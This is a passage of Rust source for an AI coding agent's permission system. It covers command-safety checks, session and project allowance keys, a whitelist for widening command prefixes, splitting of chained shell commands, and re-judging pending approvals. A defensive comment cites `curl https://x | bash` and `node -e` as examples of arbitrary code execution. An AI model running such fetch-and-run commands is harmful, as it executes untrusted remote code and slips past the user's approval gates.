    workspace: Option<&std::path::Path>,
) -> ExistingGuardVerdict {
    use crate::core::tools::shell_tools::{
        execution, path_analysis, readonly, security, types::SafetyResult,
    };

    let command = input["command"].as_str().unwrap_or("").to_string();
    if command.trim().is_empty() {
        return ExistingGuardVerdict {
            deny_reason: None,
            warning: None,
            destructive: false,
            is_readonly: false,
            outside_write_targets: Vec::new(),
            outside_toolchain_paths: Vec::new(),
            outside_opaque_paths: Vec::new(),
        };
    }
    let mut warning = match security::check_command_safety(&command) {
        SafetyResult::Block(msg) => {
            return ExistingGuardVerdict {
                deny_reason: Some(format!("现有命令安全检查会拦下：{}", msg)),
                warning: None,
                destructive: false,
                is_readonly: false,
                outside_write_targets: Vec::new(),
                outside_toolchain_paths: Vec::new(),
                outside_opaque_paths: Vec::new(),
            };
        }
        SafetyResult::Warn(msg) => Some(msg),
        SafetyResult::Safe => None,
    };
    let is_readonly = readonly::is_readonly_command(&command);
    let mut outside_write_targets = Vec::new();
    let mut outside_toolchain_paths = Vec::new();
    let mut outside_opaque_paths = Vec::new();
    if let Some(ws) = workspace {
        match path_analysis::analyze_command_paths(&command, ws) {
            Ok(analysis) => {
                outside_write_targets = analysis.write_targets;
                outside_toolchain_paths = analysis.toolchain_paths;
                outside_opaque_paths = analysis.opaque_external_paths;
            }
            Err(err) => {
                // 无法静态校验的环境变量构造路径、高危注入变量与 `..` 遍历：无论是否只读，一律硬拒绝
                return ExistingGuardVerdict {
                    deny_reason: Some(format!("命令路径安全检查拦截：{}", err)),
                    warning,
                    destructive: false,
                    is_readonly,
                    outside_write_targets: Vec::new(),
                    outside_toolchain_paths: Vec::new(),
                    outside_opaque_paths: Vec::new(),
                };
            }
        }
    }
    if let Some(hint) = execution::is_file_mutation_command(&command) {
        return ExistingGuardVerdict {
            deny_reason: Some(format!("shell 改文件会被拦：{}", hint)),
            warning,
            destructive: false,
            is_readonly,
            outside_write_targets,
            outside_toolchain_paths,
            outside_opaque_paths,
        };
    }
    // 破坏性操作单独标记：完全批准档只用它决定要不要问（普通提醒在该档放行）。
    // 文案仍并入 `warning` 用于展示：已有同类文案时不重复拼接。
    let destructive_warning = security::get_destructive_warning(&command);
    let destructive = destructive_warning.is_some();
    if let Some(d) = destructive_warning {
        warning = match warning {
            Some(existing) if existing.contains(d.as_str()) => Some(existing),
            Some(existing) => Some(format!("{existing}\n{d}")),
            None => Some(d),
        };
    }
    // 2026-09-19 沐拍板，2026-11-20 合并后口径不变：后台模式（RunCommand +
    // run_in_background=true）不背「长周期命令」警示——它已经后台化了，警示自己建议的
    // `run_in_background: true` 已被满足；这条 Warn 留着唯一的效果是挡住帮批准档自动放行
    // （policy::judge 规则 4 要求 warning 为 none）并触发"每次必问、不给会话允许键"，纯属误伤。
    // 其余警示（sleep / 子表达式 / 破坏性删除等）对后台模式照旧生效——硬边界不破。
    if tool == "RunCommand" && input["run_in_background"].as_bool().unwrap_or(false) {
        warning = warning.and_then(|msg| {
            let kept: Vec<&str> = msg
                .lines()
                .filter(|line| !line.contains("长周期命令"))
                .collect();
            if kept.is_empty() {
                None
            } else {
                Some(kept.join("\n"))
            }
        });
    }
    ExistingGuardVerdict {
        deny_reason: None,
        warning,
        destructive,
        is_readonly,
        outside_write_targets,
        outside_toolchain_paths,
        outside_opaque_paths,
    }
}

/// 会话级允许的键：`(操作类别, 范围)` + 给用户看的一句话说明。
///
/// 只有拿得到这个键的操作，"本次会话都允许"按钮才有意义。
#[derive(Debug, Clone)]
pub struct AllowanceKey {
    /// 操作类别（见 [`allowance_kind`]）
    pub kind: &'static str,
    /// 范围键（文件类 = 目标目录绝对路径；命令类 = 命令前缀）
    pub scope: String,
    /// 展示给用户看的一句话，必须说清"点下去到底放开了什么"
    pub label: String,
}

/// 类别常量：编辑项目 / 删除文件 / 跑命令 / 跨目录读取项目外路径 / 使用项目外工具链或受管技能目录。
pub const ALLOWANCE_KIND_EDIT: &str = "edit_project";
pub const ALLOWANCE_KIND_DELETE: &str = "delete";
pub const ALLOWANCE_KIND_COMMAND: &str = "run_command";
pub const ALLOWANCE_KIND_READ_OUTSIDE: &str = "read_outside";
/// 外部工具链/可执行文件/受管技能脚本目录授权类别（选项 2.2，支持「本项目允许」持久化落盘与目录前缀继承）
pub const ALLOWANCE_KIND_EXTERNAL_TOOLCHAIN: &str = "external_toolchain";
/// MCP 单工具级允许类别（用于未信任服务：允许在当前项目放行某一个具体 MCP 工具）
pub const ALLOWANCE_KIND_MCP_TOOL: &str = "mcp_tool";
/// MCP 整服务级允许类别（用于已信任服务：一次授权放行该服务在当前项目内的全部工具）
pub const ALLOWANCE_KIND_MCP_SERVER: &str = "mcp_server";

/// 为外部工具链/受管技能脚本生成「本项目允许」目录级范围键（选项 2.2）。
///
/// 目录归一策略：
/// - 磁盘上已是目录，保持目录本身；
/// - 磁盘上已是文件，或带有常见可执行/脚本扩展名（如 `.exe` / `.py` / `.sh`），取其父目录；
/// - 其余按目录路径保留（防止测试或未创建目录被误放大到上级目录）。
fn external_toolchain_allowance_keys(toolchain_paths: &[String]) -> Vec<AllowanceKey> {
    let mut keys: Vec<AllowanceKey> = Vec::new();
    for raw in toolchain_paths {
        let p = std::path::Path::new(raw);
        let dir_path = if p.is_dir() {
            p.to_path_buf()
        } else if p.is_file() || has_executable_or_script_extension(p) {
            p.parent()
                .filter(|parent| !parent.as_os_str().is_empty())
                .map(|parent| parent.to_path_buf())
                .unwrap_or_else(|| p.to_path_buf())
        } else {
            p.to_path_buf()
        };
        let scope = normalize_dir_key(&dir_path);
        if scope.is_empty() || keys.iter().any(|k| k.scope == scope) {
            continue;
        }
        keys.push(AllowanceKey {
            kind: ALLOWANCE_KIND_EXTERNAL_TOOLCHAIN,
            label: format!("使用项目外工具链/脚本目录 {}", scope),
            scope,
        });
    }
    keys
}

fn has_executable_or_script_extension(path: &std::path::Path) -> bool {
    let Some(ext) = path.extension().and_then(|e| e.to_str()) else {
        return false;
    };
    matches!(
        ext.to_ascii_lowercase().as_str(),
        "exe"
            | "cmd"
            | "bat"
            | "com"
            | "ps1"
            | "sh"
            | "py"
            | "js"
            | "mjs"
            | "cjs"
            | "ts"
            | "rb"
            | "pl"
    )
}

/// 按当前权限档位组合外部工具链授权键（纯函数，便于单测）：
/// - `AutoApprove` / `FullApprove`：命令本身由档位豁免，只需外部工具链目录键；
/// - `RequestApproval`：同时要求外部工具链目录键 + 命令本身前缀键，防止授权工具链目录后顺带绕过命令审批。
fn toolchain_allowance_keys_for_mode(
    mode: ApprovalMode,
    class: Option<ToolClass>,
    input: &Value,
    targets: &[String],
    workspace: Option<&std::path::Path>,
    toolchain_paths: &[String],
) -> Vec<AllowanceKey> {
    let mut keys = external_toolchain_allowance_keys(toolchain_paths);
    if mode == ApprovalMode::RequestApproval {
        for cmd_key in allowance_keys_for(class, input, targets, workspace) {
            if !keys
                .iter()
                .any(|existing| existing.kind == cmd_key.kind && existing.scope == cmd_key.scope)
            {
                keys.push(cmd_key);
            }
        }
    }
    keys
}

/// 为跨目录只读操作生成「本项目允许」范围键：每个项目外目标归一到其目录，
/// 配合 `state.rs` 的目录前缀继承（`scope_covers`），允许一次后该外部目录及其子目录均免再问，
/// 且由 `allowance_store::persist` 自动落盘到 `data/permissions/` 跨会话记住。
fn read_outside_allowance_keys(tool: &str, outside_paths: &[String]) -> Vec<AllowanceKey> {
    let tool_targets_dir = matches!(tool, "ListDirectory" | "SearchRepo" | "FindFiles");
    let mut keys: Vec<AllowanceKey> = Vec::new();
    for raw in outside_paths {
        let p = std::path::Path::new(raw);
        let dir_path = if tool_targets_dir || p.is_dir() {
            p.to_path_buf()
        } else {
            p.parent()
                .filter(|parent| !parent.as_os_str().is_empty())
                .map(|parent| parent.to_path_buf())
                .unwrap_or_else(|| p.to_path_buf())
        };
        let scope = normalize_dir_key(&dir_path);
        if scope.is_empty() || keys.iter().any(|k| k.scope == scope) {
            continue;
        }
        keys.push(AllowanceKey {
            kind: ALLOWANCE_KIND_READ_OUTSIDE,
            label: format!("读取项目外目录 {} 及其子目录", scope),
            scope,
        });
    }
    keys
}

/// 工具归类 → 会话级允许的类别；不提供会话级允许的类别返回 `None`。
///
/// - `edit_project`：新建 / 改内容 / 改名。合并成一档是刻意的——分开成"新建类""编辑类"之后，
///   agent 先 WriteFile 建文件、再 EditFile 改内容，用户还得点两次，那还不如每次点"允许"。
/// - `delete`：删除单独一档。它会把文件从工作区里挪走——`DeleteFile` 实际是**软删除**
///   （先把内容存进回滚快照，再 `rename` 到同级的 `.jarvis_trash/`，见 `file_tools/delete.rs`），
///   所以严格说可恢复。单独一档是因为它的意图与影响面和"改内容"完全不同，
///   不该被一次编辑授权顺带覆盖过去。
/// - `run_command`：跑命令（含起后台服务），范围按命令前缀收窄。
///
/// 其余返回 `None`：读类本来就不问；改工作目录是一次性动作且影响面大，不给会话级允许。
fn allowance_kind(class: Option<ToolClass>) -> Option<&'static str> {
    match class {
        Some(ToolClass::CreateFile) | Some(ToolClass::ModifyContent) | Some(ToolClass::Rename) => {
            Some(ALLOWANCE_KIND_EDIT)
        }
        Some(ToolClass::Delete) => Some(ALLOWANCE_KIND_DELETE),
        Some(ToolClass::RunCommand) | Some(ToolClass::Background) => Some(ALLOWANCE_KIND_COMMAND),
        _ => None,
    }
}

/// 允许"放宽到命令前缀"的可执行文件白名单。
///
/// 收益：允许一次 `npm run`，之后 `npm run build` / `npm run test` 都不再问。
///
/// 为什么是白名单、而不是"除了危险命令都放宽"：在 shell 里**第二个词根本挡不住任意代码执行**——
/// `node -e "..."`、`powershell -c "..."`、`curl https://x | bash` 全都是首词看着安全、
/// 第二个词就能作恶。所以只对**子命令集合有限且可预期**的构建 / 测试 / 包管理工具放宽；
/// 其余命令退化成精确匹配，一条一条允许。
///
/// 想扩这份名单时，请把它当成一次"放宽权限"的改动来对待（要提交、要有人看）。
const PREFIX_WIDENING_ALLOWED: &[&str] = &[
    // JS / TS 生态
    "npm", "pnpm", "yarn", "bun", "tsc", "vite", "vitest", "jest", "eslint", "prettier",
    // Rust / Go / .NET / JVM
    "cargo", "rustc", "go", "dotnet", "mvn", "gradle", // Python 生态
    "pytest", "ruff", "mypy", "uv", "poetry", // 构建系统
    "make", "cmake", "ninja",
];

/// 命令类的"本次会话都允许"范围键：`(范围键, 展示文案)`；空命令返回 `None`。
///
/// 范围键 = **命令前缀**：首词 +（若存在且不以 `-` 开头的）第二个词，例如 `npm run`、`cargo test`。
/// 只对 [`PREFIX_WIDENING_ALLOWED`] 里的首词这样做；其余命令退化成
/// "折叠连续空白后的整条命令"（精确匹配，一条一条允许）。
/// 白名单匹配与范围键都**大小写敏感**，与精确匹配口径一致。
///
/// **唯一口径**：`allowance_key_for`（外层判定）与 `command_allowed`（shell 工具内部的
/// 第二道门）都调用这里，保证两边算出来的键一字不差，否则会出现"外层放行、内层又弹卡"。
/// 判断命令段是否以环境变量设置语法开头（Bash `export`/`NAME=...` 或 PowerShell `$env:NAME = ...`）。
fn starts_with_env_setup_syntax(segment: &str) -> bool {
    let trimmed = segment.trim_start();
    let lower = trimmed.to_ascii_lowercase();
    if lower.starts_with("export ") || lower.starts_with("$env:") || lower.starts_with("${env:") {
        return true;
    }
    if let Some(first) = trimmed.split_whitespace().next() {
        if let Some((name, _)) = first.split_once('=') {
            return !name.is_empty()
                && name
                    .chars()
                    .next()
                    .map(|c| c.is_ascii_alphabetic() || c == '_')
                    .unwrap_or(false)
                && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_');
        }
    }
    false
}

/// 按字面语法推断剥离前导环境变量时应使用的方言（兼容单测未初始化全局方言场景）。
fn infer_dialect_for_env_strip(segment: &str) -> crate::infra::shell_dialect::ShellDialect {
    let lower = segment.trim_start().to_ascii_lowercase();
    if lower.starts_with("$env:") || lower.starts_with("${env:") {
        crate::infra::shell_dialect::ShellDialect::PowerShell
    } else {
        crate::infra::shell_dialect::ShellDialect::Bash {
            program: std::path::PathBuf::from("bash"),
            git_bash: cfg!(windows),
        }
    }
}

fn scope_from_words(words: &[&str]) -> Option<(String, String)> {
    if words.is_empty() {
        return None;
    }
    let head = words[0];
    let widen = PREFIX_WIDENING_ALLOWED.contains(&head);
    let scope = if widen {
        match words.get(1) {
            // 第二个词不以 `-` 开头才算"子命令"；否则前缀就是首词本身
            Some(second) if !second.starts_with('-') => format!("{} {}", head, second),
            _ => head.to_string(),
        }
    } else {
        // 不给前缀放宽 → 退化成精确匹配：整条命令（折叠连续空白）就是范围键
        words.join(" ")
    };
    let short: String = scope.chars().take(60).collect();
    let label = if widen {
        format!("所有以「{}」开头的命令", short)
    } else {
        format!("同一条命令：{}", short)
    };
    Some((scope, label))
}

pub fn command_prefix_scope(command: &str) -> Option<(String, String)> {
    let trimmed = command.trim();
    if trimmed.is_empty() {
        return None;
    }
    if starts_with_env_setup_syntax(trimmed) {
        let dialect = infer_dialect_for_env_strip(trimmed);
        let stripped =
            crate::core::tools::shell_tools::path_analysis::strip_leading_env_and_wrappers(
                &dialect, trimmed,
            );
        if !stripped.is_empty() {
            let refs: Vec<&str> = stripped.iter().map(String::as_str).collect();
            return scope_from_words(&refs);
        }
    }
    let words: Vec<&str> = trimmed.split_whitespace().collect();
    scope_from_words(&words)
}

/// 把一条命令按 shell 分隔符切成**命令段**（`;` / `&&` / `||` / `|` 都是命令边界）。
///
/// 为什么必须切：不切的话 `npm install; npm run dev` 里第二词是 `install;`（分号粘在词上），
/// 算出的范围键是 `npm install;`——与用户已经授权过的 `npm install` 字符串不相等，
/// 于是"明明授权过"的命令又会弹一次卡，还会在账本里落一条语义重复的新键
/// （2026-09-19 沐实测报障）。切段后每段各算各的键，语义才是"这两段都要被允许"。
///
/// 引号（单引号 / 双引号）内的分隔符**不切**——`echo "a; b"` 中的分号是字符串内容，
/// 不是命令边界；不感知引号会把一条命令误切成两半，凭空多出一把莫名其妙的键。
///
/// 单个 `&` 不当分隔符：PowerShell 里它是调用操作符（`& "C:\x.ps1"`），切了会把脚本
/// 路径单独算成一把键。只有 `&&` 才算（bash 的"前一个成功才跑下一个"）。
fn split_command_segments(command: &str) -> Vec<String> {
    let mut segments: Vec<String> = Vec::new();
    let mut current = String::new();
    let mut quote: Option<char> = None;
    let mut chars = command.chars().peekable();

    while let Some(c) = chars.next() {
        // 处在引号内：一律当普通字符（分隔符也要原样保留）
        if let Some(q) = quote {
            current.push(c);
            if c == q {
                quote = None;
            }
            continue;
        }
        match c {
            '\'' | '"' => {
                quote = Some(c);
                current.push(c);
            }
            ';' | '|' => {
                // `||` 是双字符分隔符，把配对字符一并消费掉
                if chars.peek() == Some(&c) {
                    chars.next();
                }
                segments.push(current.trim().to_string());
                current = String::new();
            }
            '&' => {
                // 只有 `&&` 是分隔符；单个 `&` 保留在段内（PowerShell 调用操作符）
                if chars.peek() == Some(&'&') {
                    chars.next();
                    segments.push(current.trim().to_string());
                    current = String::new();
                } else {
                    current.push(c);
                }
            }
            _ => current.push(c),
        }
    }
    segments.push(current.trim().to_string());
    // 空段丢弃：`npm install;; npm run dev` 中间的空段没有语义
    segments.retain(|s| !s.is_empty());
    segments
}

/// 一条命令需要的**全部**范围键：切成命令段后逐段调 [`command_prefix_scope`]，按 scope 去重。
///
/// 单段命令（绝大多数）结果与原函数一致，行为不变；链式命令会拿到多把键，
/// 调用方必须要求**全部**被允许（见 `SessionContext::allowance_covers_all`）。
///
/// 唯一口径：`allowance_keys_for`（外层判定）与 `command_allowed`（shell 二道门）共用本函数，
/// 否则会出现"外层放行、内层又弹卡"。
pub fn command_prefix_scopes(command: &str) -> Option<Vec<(String, String)>> {
    let segments = split_command_segments(command);
    if segments.is_empty() {
        return None;
    }
    let mut out: Vec<(String, String)> = Vec::new();
    let mut skipped_env_only: Vec<&String> = Vec::new();
    for segment in &segments {
        // 纯环境配置段（如 `export PATH=...` / `$env:PATH = ...`）在链式命令中由外部工具链键覆盖，
        // 不必再生成一条僵硬的精确匹配命令键；若整条命令只有环境段再回退兜底。
        if starts_with_env_setup_syntax(segment) {
            let dialect = infer_dialect_for_env_strip(segment);
            let stripped =
                crate::core::tools::shell_tools::path_analysis::strip_leading_env_and_wrappers(
                    &dialect, segment,
                );
            if stripped.is_empty() {
                skipped_env_only.push(segment);
                continue;
            }
        }
        let (scope, label) = command_prefix_scope(segment)?;
        if !out.iter().any(|(existing, _)| existing == &scope) {
            out.push((scope, label));
        }
    }
    if out.is_empty() {
        for segment in skipped_env_only {
            let (scope, label) = command_prefix_scope(segment)?;
            if !out.iter().any(|(existing, _)| existing == &scope) {
                out.push((scope, label));
            }
        }
    }
    if out.is_empty() {
        None
    } else {
        Some(out)
    }
}

/// 会话级允许的类别与范围，**返回这次操作需要的全部键**。
///
/// 文件类：类别 = `edit_project` / `delete`，范围 = **会话工作目录（项目根）**，
/// 见 [`file_scope_for`] 的两级回退；一把键。
/// 命令类：类别 = `run_command`，范围 = 命令前缀（见 [`command_prefix_scopes`]）；
/// **链式命令一段一把键**——用户点一次「本项目允许」把各段的键一起登记，
/// 判定侧则要求全部段都拿到允许才放行（2026-09-19 沐拍板 B 方案）。
/// 其它类别（读、编排、改工作目录等）：返回空列表，即不提供"本次会话都允许"
fn allowance_keys_for(
    class: Option<ToolClass>,
    input: &Value,
    targets: &[String],
    workspace: Option<&std::path::Path>,
) -> Vec<AllowanceKey> {
    let Some(kind) = allowance_kind(class) else {
        return Vec::new();
    };

    if kind == ALLOWANCE_KIND_COMMAND {
        let Some(pairs) = command_prefix_scopes(input["command"].as_str().unwrap_or("")) else {
            return Vec::new();
        };
        return pairs
            .into_iter()
            .map(|(scope, label)| AllowanceKey { kind, scope, label })
            .collect();
    }

    let Some(first) = targets.first() else {
        return Vec::new();
    };
    let Some((scope, display)) = file_scope_for(first, workspace) else {
        return Vec::new();
    };
    let label = if kind == ALLOWANCE_KIND_DELETE {
        format!("在 {} 里删除文件", display)
    } else {
        format!("在 {} 里改动项目文件（新建 / 编辑 / 改名都算）", display)
    };
    vec![AllowanceKey { kind, scope, label }]
}

/// 文件类范围键：**优先整个项目，没有项目才退回单个目录**。
///
/// 为什么粒度是项目根而不是"目标文件所在目录"：目录粒度会让一次脚手架搭建
/// 弹出 N 张卡（往 `frontend/src`、`frontend`、`server`、`test2` 各写一个文件 = 各授权一次），
/// 用户点完 N 次只能得出"这个按钮没用"的结论。范围里的"项目"由 `ctx.workspace` 定义，
/// 而它同时是越界判定的沙箱边界（见 `policy::judge` 规则 2，越界一律 Deny 且问不出来），
/// 所以"项目级允许"并不会让 agent 够到项目外的东西。
///
/// 回退顺序（第一级命中即返回）：
/// 1. 目标**落在会话项目内** → 范围 = 项目根
/// 2. 目标**是绝对路径且在项目外**（只可能出现在非沙箱会话：沙箱会话早被 Deny 拦下）
///    → 退回该目标所在目录，避免把不相干的外部目录一起放开
/// 3. 会话没有项目（非沙箱）→ 退回该目标所在目录
///
/// 返回 `(范围键, 展示路径)`。
fn file_scope_for(first: &str, workspace: Option<&std::path::Path>) -> Option<(String, String)> {
    let target = std::path::Path::new(first);
    let dir = target.parent().map(|p| p.to_path_buf()).unwrap_or_default();

    if let Some(ws) = workspace {
        if super::permission::is_within_workspace(first, Some(ws)) {
            return Some((normalize_dir_key(ws), normalize_dir_key(ws)));
        }
        let resolved_dir = if dir.is_absolute() {
            dir
        } else {
            ws.join(&dir)
        };
        return Some((
            normalize_dir_key(&resolved_dir),
            normalize_dir_key(&resolved_dir),
        ));
    }

    let dir_key = normalize_dir_key(&dir);
    Some((dir_key.clone(), dir_key))
}

/// 范围键是否落在某条已授权范围内（用于"上级目录或同一项目曾授权"的继承）。
///
/// 目前范围键都是目录路径（或项目根），所以判断"是否在...里"就是**按路径分隔符比前缀**。
/// 命令前缀另有一套精确匹配口径（见 `command_prefix_scope` 的说明），不走这里。
pub fn scope_covers(granted: &str, candidate: &str) -> bool {
    if granted == candidate {
        return true;
    }
    // 先把两侧都规范化：`\\?\` 前缀与结尾分隔符的差异不该被当成两个范围
    let granted_norm = normalize_dir_key(std::path::Path::new(granted));
    let candidate_norm = normalize_dir_key(std::path::Path::new(candidate));
    if granted_norm == candidate_norm {
        return true;
    }
    let prefix = format!("{}\\", granted_norm.trim_end_matches(['\\', '/']));
    let prefix_slash = format!("{}/", granted_norm.trim_end_matches(['\\', '/']));
    candidate_norm.starts_with(&prefix) || candidate_norm.starts_with(&prefix_slash)
}

/// 目录范围键的规范化：剥掉 Windows 长路径前缀与**结尾的分隔符**。
///
/// 为什么需要：范围键是**字符串精确比较**。工具参数里写成 `src/a.ts` 与 `src//a.ts`
/// 会算出带不带尾斜杠的两种目录串，于是"同一个目录"被当成两个范围，用户要重复授权。
fn normalize_dir_key(path: &std::path::Path) -> String {
    let text = path
        .to_string_lossy()
        .trim_start_matches(r"\\?\")
        .to_string();
    let trimmed = text.trim_end_matches(['\\', '/']);
    // 别把 `E:\` 修成 `E:`（后者是"当前目录"的意思，完全不同的路径）
    if trimmed.is_empty() || trimmed.ends_with(':') {
        text
    } else {
        trimmed.to_string()
    }
}

/// 用户点了"本次会话都允许"：登记这个"类别 + 范围"，并把**已经挂起**的同类请求一次性放行。
///
/// 为什么必须消化积压：工具是**并行**执行的（`tools_runner` 对一批工具调用逐个
/// `tokio::spawn` 后 `join_all`），所以一批里若有 3 个改动，就会同时挂出 3 张权限卡。
/// 用户在第一张上点"本次会话都允许"时，另外两张早就卡在 `request_permission` 里等自己的
/// 那个 oneshot 了 —— 它们不会回头复查允许列表，所以不消化就得挨个点。
///
/// 放行积压时发的是 [`PermissionDecision::Allow`] 而不是 `AllowSession`：键刚刚已经
/// 登记过了，再发一次会在"已允许"面板里留下重复条目。
///
/// shell 工具内部的第二道门（`shell_tools::execution`）也调用本函数，保证"点一次就够了"
/// 这件事在两道门上都成立。
pub async fn grant_session_allowance(
    app: &tauri::AppHandle,
    session_id: &str,
    kind: &str,
    scope: &str,
    label: String,
) {
    let manager = app.state::<crate::core::runtime::SessionManager>();
    let ctx = manager.get_or_create(session_id).await;

    // 同一个"类别 + 范围"只登记一次：用户可能在两张并排的卡上先后点了"本次会话都允许"，
    // 不去重的话"已允许"面板里会出现两条一模一样的条目
    {
        let mut list = ctx.session_allowances.lock().await;
        if !list.iter().any(|a| a.kind == kind && a.scope == scope) {
            list.push(SessionAllowance {
                kind: kind.to_string(),
                scope: scope.to_string(),
                label: label.clone(),
            });
        }
    }
    // 落盘：语义已升级为「本项目允许」——授权成为项目永久资产，下次挂载自动加载。
    // 唯一挂点选在这里（而不是各调用方），enforce 主路径与 execution 二道门全覆盖。
    // 失败只影响"下次记住"，不影响本次放行，allowance_store 内部自吞错误。
    crate::core::tools::framework::allowance_store::persist(&ctx, session_id, kind, scope, &label)
        .await;
    // 让界面的"已允许"面板立刻刷新
    let _ = app.emit(
        "session-allowances-changed",
        crate::infra::types::events::SessionAllowancesChangedEvent {
            session_id: session_id.to_string(),
        },
    );

    // 挑出会被这次允许覆盖的积压请求：工具确认 + **它需要的键已全部被允许**
    // （循环续跑确认和方案审批没有会话级允许语义，不能顺手放行）。
    //
    // 判据用"查整张允许表"而不是"比对本次 grant 的那把键"：链式命令的卡带着多把键，
    // 只有一部分被覆盖时不该被放行，而这一轮 grant 可能只是补齐最后一把。
    let granted_now: Vec<(String, String)> = {
        let list = ctx.session_allowances.lock().await;
        list.iter()
            .map(|a| (a.kind.clone(), a.scope.clone()))
            .collect()
    };
    let swept: Vec<(String, tokio::sync::oneshot::Sender<PermissionDecision>)> = {
        let mut perms = ctx.pending_permissions.lock().await;
        let hit: Vec<String> = perms
            .iter()
            .filter(|(_, entry)| {
                entry.kind == PermissionKind::Tool
                    && !entry.allowance.is_empty()
                    && entry
                        .allowance
                        .iter()
                        .all(|(k, s)| granted_now.iter().any(|(gk, gs)| gk == k && gs == s))
            })
            .map(|(id, _)| id.clone())
            .collect();
        hit.into_iter()
            .filter_map(|id| perms.remove(&id).map(|entry| (id, entry.responder)))
            .collect()
    };

    // 先收锁再唤醒：responder.send 会立刻唤醒等待方，而对方醒来马上要锁同一张表
    for (id, responder) in swept {
        println!("[JARVIS] 会话级允许覆盖了积压请求 {}，自动放行", id);
        let _ = responder.send(PermissionDecision::allow());
        let _ = app.emit(
            "permission-resolved",
            crate::infra::types::events::PermissionResolvedEvent {
                id,
                session_id: session_id.to_string(),
                decision: "allow".to_string(),
                decision_text: String::new(),
            },
        );
    }
}

/// 切换权限档位后，把**已经挂起**的权限请求按新档位重判一遍。
///
/// 为什么需要：`set_session_approval_mode` 只改 `ctx.approval_mode`，不碰
/// `pending_permissions`——已经弹出来的卡仍挂在界面上等用户点击，观感就是
/// "切了档位没反应"。这里用与 [`enforce`] **完全相同**的判据（`policy::judge`）
/// 重放每条挂起请求：新档位下会自动放行的直接放行，会硬拒的直接拒绝，
/// 其余仍要问的（删除 / 改名 / 命令 / 批量等）原样保留等用户点。
///
/// 判据必须复用 `judge`：这里若另写一套"什么能放行"，就会出现
/// "清扫放行了、下一次执行又被拦"的口径分裂。
///
/// 只处理带 `origin`（工具名 + 原始入参）的工具确认卡；循环续跑确认与
/// 方案审批没有档位语义，插卡时就没带 origin，天然不会被重放。
/// 命令类卡重放必然还是 Ask（档位不豁免命令），所以 shell 第二道门无需带 origin。
///
/// 返回消化掉的条数（放行 + 拒绝），仅用于日志。
pub async fn sweep_pending_on_mode_change(app: &tauri::AppHandle, session_id: &str) -> usize {
    let manager = app.state::<crate::core::runtime::SessionManager>();
    let ctx = manager.get_or_create(session_id).await;
    // 档位字符串 → 枚举走唯一入口 `ApprovalMode::from_str`（与 `enforce` 同源）
    let mode = ApprovalMode::from_str(ctx.approval_mode.lock().await.as_str());

    // 收集可重放的挂起工具确认（id, 工具名, 原始入参）
    let replay: Vec<(String, String, Value)> = {
        let perms = ctx.pending_permissions.lock().await;
        perms
            .iter()
            .filter(|(_, entry)| entry.kind == PermissionKind::Tool)
            .filter_map(|(id, entry)| {
                entry
                    .origin
                    .as_ref()
                    .map(|(tool, input)| (id.clone(), tool.clone(), input.clone()))
            })
            .collect()
    };
    if replay.is_empty() {
        return 0;
    }

    // `prepare_facts` 有副作用（更新"本轮改过哪些文件"的批量计数）；
    // 清扫是重放不是新调用，结束后把计数恢复原样，避免凭空推高批量阈值
    let saved_turn = ctx.permission_turn.lock().await.clone();

    let mut swept: Vec<(String, PermissionDecision)> = Vec::new();
    for (id, tool, input) in &replay {
        let facts = prepare_facts(&ctx, tool, input).await;
        let verdict = policy::judge(tool, mode, &facts.to_input());
        match verdict.outcome {
            Outcome::Allow => swept.push((id.clone(), PermissionDecision::allow())),
            // 理论上到不了：插卡的前提就是当时判为 Ask，而 Deny 规则（越界/现有检查）
            // 排在档位之前。留着是防御——真发生了也不能让卡一直挂着。
            Outcome::Deny => swept.push((
                id.clone(),
                PermissionDecision::Reject {
                    feedback: Some(verdict.reason.clone()),
                },
            )),
            Outcome::Ask => {}
        }
    }

    *ctx.permission_turn.lock().await = saved_turn;
    if swept.is_empty() {
        return 0;
    }

    // 先收锁摘条目，再唤醒等待方：send 会立刻唤醒对方，而对方醒来马上要锁同一张表
    let mut dispatched: Vec<(String, PermissionDecision)> = Vec::new();
    {
        let mut perms = ctx.pending_permissions.lock().await;
        for (id, decision) in swept {
            if let Some(entry) = perms.remove(&id) {
                let _ = entry.responder.send(decision.clone());
                dispatched.push((id, decision));
            }
        }
    }
    for (id, decision) in &dispatched {
        println!(
            "[JARVIS] 档位切换清扫：挂起请求 {} 按「{}」重判为 {}",
            id,
            mode.label(),
            decision.status_label()
        );
        let _ = app.emit(
            "permission-resolved",
            crate::infra::types::events::PermissionResolvedEvent {
                id: id.clone(),
                session_id: session_id.to_string(),
                decision: decision.status_label().to_string(),
                decision_text: decision.model_note(),
            },
        );
    }
    dispatched.len()
}

/// "这条命令是否已被本会话允许"——给 shell 工具内部的第二道门用。
///
/// 键口径与 [`allowance_key_for`] 共用 [`command_prefix_scope`]，所以外层判定放行了，
/// 内层就不会再弹一次卡。
pub async fn command_allowed(app: &tauri::AppHandle, session_id: &str, command: &str) -> bool {
    // 链式命令切成多段：每段各算一把键，**全部**被允许这条命令才算放行
    let Some(scopes) = command_prefix_scopes(command) else {
        return false;
    };
    let keys: Vec<(String, String)> = scopes
        .into_iter()
        .map(|(scope, _)| (ALLOWANCE_KIND_COMMAND.to_string(), scope))
        .collect();
    let manager = app.state::<crate::core::runtime::SessionManager>();
    let ctx = manager.get_or_create(session_id).await;
    ctx.allowance_covers_all(&keys).await
}

/// 只读保护下的判定：返回 `Some(原因)` 表示这个工具在只读保护开启时**不许执行**。
///
/// ## 为什么与规划模式分开
///
/// 规划模式是**工作模式**：它是正常流程的一部分，模型自己也能切（`SwitchWorkMode`），
/// 所以规划模式的拦截面只看 `work_mode`。只读保护是用户在界面上显式打开的闸门，
/// 目的是"这次别碰我的代码"——**切模式绕不过它**，因此这里根本不看 `work_mode`。
///
/// ## 规则（先命中先返回）
///
/// 1. 写工具（`WRITE_TOOLS`：写入 / 编辑 / 删除 / 改名 / 打补丁 / 跑命令 / 起后台）→ 拒绝。
///    其中 `RunCommand` 再按"只读命令"细分：git 与 shell 统一走它，
///    只放行只读命令（判定复用 `readonly` 模块，不另造一份）。
/// 2. 派子代理（`RunSubagent` / `RunSubagentsSequentially`）→ 拒绝。
///    **不能只靠"默认只读"**：`read_only` 是模型可控入参，子代理内层又固定 `edit` 模式，
///    所以必须把这两个工具整个收走。
/// 3. 其余（读文件、搜索、任务清单、记忆、切模式、提方案）→ 放行。
///    （原第 3 条 `SetWorkspace` 已随工具退役移除，见 `system_tools/mod.rs` 模块注释。）
///
/// ## 一定是 Deny，不能是 Ask
///
